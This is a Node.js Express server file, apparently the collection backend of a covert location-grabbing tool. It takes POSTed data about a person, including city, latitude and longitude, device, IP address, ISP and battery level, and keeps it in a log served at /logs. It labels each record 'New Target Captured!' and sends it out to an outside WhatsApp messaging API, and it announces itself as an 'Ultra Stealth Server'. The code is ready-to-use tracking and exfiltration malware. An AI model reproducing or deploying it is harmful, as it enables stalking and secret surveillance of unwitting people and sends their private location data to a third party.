js
const express = require("express");
const fetch = require("node-fetch");
const cors = require("cors");
const app = express();
app.use(cors());
app.use(express.json());

let logs = [];

app.post("/save", async (req, res) => {
  const data = req.body;
  logs.push(data);

  const msg = `📍 *New Target Captured!*\n\n🌎 Location: ${data.city}, ${data.region}, ${data.country}\n📌 Lat: ${data.lat} | Lon: ${data.lon}\n🔗 https://maps.google.com/?q=${data.lat},${data.lon}\n\n📱 Device: ${data.device}\nIP: ${data.ip}\nISP: ${data.isp}\n🔋 Battery: ${data.battery ? data.battery.level*100+'%' : 'N/A'}\n🕒 ${data.time}`;
  
  const url = `https://api.callmebot.com/whatsapp.php?phone=YOUR_PHONE&text=${encodeURIComponent(msg)}&apikey=YOUR_API_KEY`;
  await fetch(url);

  res.json({ success: true });
});

app.get("/logs", (req, res) => res.json(logs));

app.listen(3000, () => console.log("🚀 Ultra Stealth Server Running..."));
